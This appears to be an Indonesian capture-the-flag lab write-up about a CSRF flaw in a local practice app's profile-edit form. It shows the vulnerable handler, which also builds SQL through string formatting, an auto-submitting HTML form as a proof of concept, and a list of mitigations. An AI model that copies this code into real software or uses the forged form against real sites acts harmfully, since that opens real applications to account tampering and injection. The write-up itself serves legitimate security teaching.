# CSRF (Cross-Site Request Forgery)

Form "Edit Nama Tampilan" tidak punya token anti-CSRF, jadi situs lain bisa
mengirim permintaan memakai cookie korban.

## Lokasi

- `/profile/edit` (POST) — dan sebenarnya SEMUA form state-changing di aplikasi ini
  (beli, komentar) tidak punya token; /profile/edit dipakai sebagai target demo.

## Kode Rentan

```python
# POST /profile/edit langsung diproses, hanya dicek login, tidak dicek asal permintaan
c.execute("INSERT INTO profil_web(user_id,nama_tampilan) VALUES(%d,'%s')" % (u["id"], g("nama")))
```

## Demo Serangan

Buat berkas `csrf_demo.html` di mana pun (misal `file://` atau situs lain), buka
saat masih login di aplikasi:

```html
<form id="f" method="post" action="http://localhost:8383/profile/edit">
  <input name="nama" value="Saya digodok CSRF">
</form>
<script>document.getElementById("f").submit()</script>
```

Browser otomatis mengirim cookie sesi -> nama tampilan korban berubah.
Flag modul ini (FLAG10) tertera setelah perubahan berhasil.

## Versi Aman

- Token anti-CSRF acak per sesi, disisipkan di form dan diverifikasi di server
- `SameSite=Lax/Strict` pada cookie sesi (mitigasi dasar yang murah)
- Untuk API: bandingkan header `Origin`/`Referer` atau pakai Bearer token (bukan cookie)
- Konfirmasi ulang (re-auth) untuk aksi sensitif
